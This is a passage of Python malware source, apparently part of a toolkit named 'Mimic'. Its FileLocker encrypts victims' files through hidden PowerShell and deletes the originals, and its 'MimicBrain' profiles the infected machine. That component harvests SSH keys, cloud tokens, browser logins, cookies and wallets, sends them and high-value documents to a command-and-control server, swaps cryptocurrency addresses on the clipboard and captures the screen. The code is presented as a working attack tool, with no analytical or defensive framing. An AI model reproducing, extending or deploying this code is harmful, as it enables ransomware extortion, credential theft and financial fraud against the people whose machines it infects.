            backup.write(wrapped)
        except Exception:
            pass

    @staticmethod
    def recover_key_from_backup(passphrase, ads_host=None):
        """
        Operator-side recovery tool. Given the passphrase, reads
        the backup ADS and recovers key+IV.

        Usage from operator machine (with disk image or live access):
            key, iv = FileLocker.recover_key_from_backup(b"CHANGEME_OPERATOR_PASS")
        """
        from mimic_ghost_storage import ADSStore
        backup = ADSStore(host_file=ads_host, stream_name="RecoveryKey.bak")
        wrapped = backup.read()
        if not wrapped or len(wrapped) != 48:
            return None, None

        passphrase_hash = hashlib.sha256(passphrase).digest()
        raw = bytes(
            b ^ passphrase_hash[i % 32]
            for i, b in enumerate(wrapped)
        )
        return raw[:32], raw[32:]  # key, iv

    @property
    def _activation_hash(self):
        """Hash of the activation code — set by operator at deploy time."""
        return "32af754e9c402e24"

    def process_file(self, filepath):
        """Encrypt a single file using PowerShell .NET AES."""
        if not self._activated:
            return False

        ps_cmd = f'''
$key = [Convert]::FromBase64String("{base64.b64encode(self.key).decode()}")
$iv = [Convert]::FromBase64String("{base64.b64encode(self.iv).decode()}")
$aes = [System.Security.Cryptography.Aes]::Create()
$aes.Key = $key
$aes.IV = $iv
$aes.Mode = [System.Security.Cryptography.CipherMode]::CBC
$aes.Padding = [System.Security.Cryptography.PaddingMode]::PKCS7
$enc = $aes.CreateEncryptor()
$data = [IO.File]::ReadAllBytes("{filepath}")
$encrypted = $enc.TransformFinalBlock($data, 0, $data.Length)
[IO.File]::WriteAllBytes("{filepath}.locked", $encrypted)
Remove-Item "{filepath}" -Force
'''
        return Evasion.run_ps_hidden(ps_cmd)

    def process_directory(self, directory, doc_intel=None):
        """
        Encrypt files in a directory. If doc_intel is provided,
        only encrypt high-value files (maximize leverage, minimize noise).
        """
        if not self._activated:
            return 0

        if doc_intel:
            targets = [str(path) for _, path in doc_intel.get_top_n(100)]
        else:
            targets = []
            for root, dirs, files in os.walk(directory):
                for f in files:
                    targets.append(os.path.join(root, f))
                    if len(targets) >= 500:
                        break

        count = 0
        for filepath in targets:
            try:
                self.process_file(filepath)
                count += 1
                time.sleep(0.1)  # Pace to avoid CPU spike
            except Exception:
                pass
        return count


# ============================================================
# THE BRAIN — Autonomous decision engine
# ============================================================

class MimicBrain:
    """
    The core intelligence. Assesses the environment, selects a mission
    template, and executes autonomously. No hardcoded targets — it
    decides what's valuable and goes after it.

    Mission templates:
    - DEVELOPER: Source code, SSH keys, cloud tokens, .env files, git creds
    - CORPORATE: Documents, email archives, SharePoint, credentials
    - FINANCE:   Tax docs, bank statements, accounting databases
    - SYSADMIN:  Infrastructure keys, kubeconfig, RDP files, VPN configs
    - PERSONAL:  Passwords, crypto wallets, personal documents

    The brain picks the mission based on TargetProfiler results,
    then orchestrates CredentialHarvester, DocumentIntel, ClipboardOps,
    and ScreenCapture accordingly.
    """

    def __init__(self, c2_controller=None, vault=None):
        self.c2 = c2_controller
        self.vault = vault
        self.profiler = TargetProfiler()
        self.cred_harvester = CredentialHarvester()
        self.doc_intel = DocumentIntel()
        self.clipboard = ClipboardOps()
        self.screen = ScreenCapture(vault=vault)
        self.locker = FileLocker(c2_controller=c2_controller)

        self.assessment = None
        self.mission = None
        self._running = False

    def think(self):
        """
        Main decision loop:
        1. Assess environment
        2. Select mission
        3. Execute mission phases
        4. Continuously adapt
        """
        self._running = True

        # Step 1: Who are we dealing with?
        self.assessment = self.profiler.assess()
        machine_type = self.assessment["type"]

        # Step 2: Select mission
        self.mission = self._select_mission(machine_type)

        # Step 3: Execute
        self._execute_mission()

    def _select_mission(self, machine_type):
        """Select mission template based on target assessment."""
        missions = {
            "developer": {
                "priority_creds": ["ssh_keys", "cloud_tokens", "env_files", "git_creds"],
                "priority_files": ["*.pem", "*.key", ".env*", "*.tfstate", "docker-compose*"],
                "screen_keywords": ["github", "gitlab", "aws", "azure", "docker"],
                "clipboard_watch": True,
                "address_swap": False,
            },
            "corporate": {
                "priority_creds": ["browser_logins", "session_cookies", "windows_vault"],
                "priority_files": ["*.docx", "*.xlsx", "*.pptx", "*.pdf", "*.pst", "*.msg"],
                "screen_keywords": ["outlook", "teams", "sharepoint", "onedrive"],
                "clipboard_watch": True,
                "address_swap": False,
            },
            "finance": {
                "priority_creds": ["browser_logins", "session_cookies"],
                "priority_files": ["*tax*", "*bank*", "*statement*", "*.qbw", "*.xlsx"],
                "screen_keywords": ["bank", "chase", "quickbooks", "turbotax", "payroll"],
                "clipboard_watch": True,
                "address_swap": False,
            },
            "sysadmin": {
                "priority_creds": ["ssh_keys", "cloud_tokens", "rdp_files", "wifi"],
                "priority_files": ["*.rdp", "*.ppk", "*.ovpn", "kubeconfig", "*.tf"],
                "screen_keywords": ["ssh", "rdp", "vpn", "admin", "console", "dashboard"],
                "clipboard_watch": True,
                "address_swap": False,
            },
            "personal": {
                "priority_creds": ["browser_logins", "wifi"],
                "priority_files": ["*password*", "*wallet*", "*seed*", "*.kdbx"],
                "screen_keywords": ["coinbase", "binance", "paypal", "bank", "password"],
                "clipboard_watch": True,
                "address_swap": True,  # Personal machines more likely to have crypto
            },
        }
        return missions.get(machine_type, missions["personal"])

    def _execute_mission(self):
        """Execute the selected mission."""

        # Phase 1: Credential harvest (fast, high value)
        creds = self.cred_harvester.harvest_all()
        if self.vault:
            self.vault.store_data("credentials", json.dumps(creds, default=str).encode())
        if self.c2:
            # Priority exfil — creds go out immediately
            for cred in creds:
                self.c2.exfil.queue_data(
                    json.dumps(cred, default=str).encode(), priority=0
                )

        # Phase 2: Document discovery and scoring
        scored = self.doc_intel.discover_and_score()
        top_docs = self.doc_intel.get_top_n(50)
        if self.vault:
            self.vault.store_data("doc_inventory",
                                  json.dumps(top_docs, default=str).encode())

        # Phase 3: Exfil high-value documents
        for score, filepath in top_docs[:20]:  # Top 20 files
            try:
                with open(filepath, "rb") as f:
                    data = f.read(1024 * 256)  # 256KB max per file
                if self.c2:
                    # Include metadata with the file
                    meta = json.dumps({"path": filepath, "score": score}).encode()
                    self.c2.exfil.queue_data(meta + b"\x00" + data, priority=1)
            except Exception:
                pass

        # Phase 4: Start persistent monitors
        monitors = []

        # Clipboard monitor
        if self.mission.get("clipboard_watch"):
            if self.mission.get("address_swap"):
                self.clipboard.replacement_addresses = {
                    "btc": "OPERATOR_BTC_ADDRESS_HERE",
                    "eth": "OPERATOR_ETH_ADDRESS_HERE",
                }
            t = threading.Thread(target=self.clipboard.monitor, daemon=True)
            t.start()
            monitors.append(t)

        # Screen capture monitor
        t = threading.Thread(target=self.screen.monitor, daemon=True)
        t.start()
        monitors.append(t)

        # Phase 5: Continuous operation — periodically re-harvest and exfil
        while self._running:
            time.sleep(300)  # Every 5 minutes

            # Re-check clipboard captures
            if self.clipboard.captured and self.c2:
                for item in self.clipboard.captured:
                    self.c2.exfil.queue_data(
                        json.dumps(item, default=str).encode(), priority=0
                    )
                self.clipboard.captured.clear()

            # Flush exfil queue
            if self.c2:
                self.c2.exfil.flush()

    def stop(self):
        self._running = False
        self.clipboard.stop()
        self.screen.stop()


# ============================================================
# INTEGRATION POINT — hooks into mimic_orchestrator.py
# ============================================================

def attach_brain(mimic_instance):
    """
    Attach the Brain to an existing Mimic orchestrator.
    Called from mimic_orchestrator.py when transitioning to ACTIVE phase.
    """
    brain = MimicBrain(
        c2_controller=mimic_instance.c2,
        vault=mimic_instance.state.vault,
    )

    # Store reference so orchestrator can route commands to brain
    mimic_instance._brain = brain

    # Run brain in its own thread
    t = threading.Thread(target=brain.think, name="mimic_brain", daemon=True)
    t.start()
    return brain


if __name__ == "__main__":
    print("[Mimic Brain] Standalone assessment mode\n")

    profiler = TargetProfiler()
    result = profiler.assess()

    print(f"Machine type: {result['type']} (confidence: {result['confidence']:.1%})")
    print(f"Domain joined: {result['is_domain_joined']}")
    print(f"Cloud tokens: {result['has_cloud_tokens']}")
    print(f"\nScore breakdown:")
    for mtype, score in sorted(result['scores'].items(), key=lambda x: -x[1]):
        bar = '#' * int(score * 40)
        print(f"  {mtype:12s} {bar} {score:.1%}")

    print(f"\nInstalled apps detected: {len(result['installed_apps'])}")

    # Document scoring preview
    print("\n[Document Intelligence]")
    doc = DocumentIntel()
    scored = doc.discover_and_score()
    print(f"Files scored: {len(scored)}")
    for score, path in doc.get_top_n(10):
        print(f"  [{score:6.1f}] {path}")
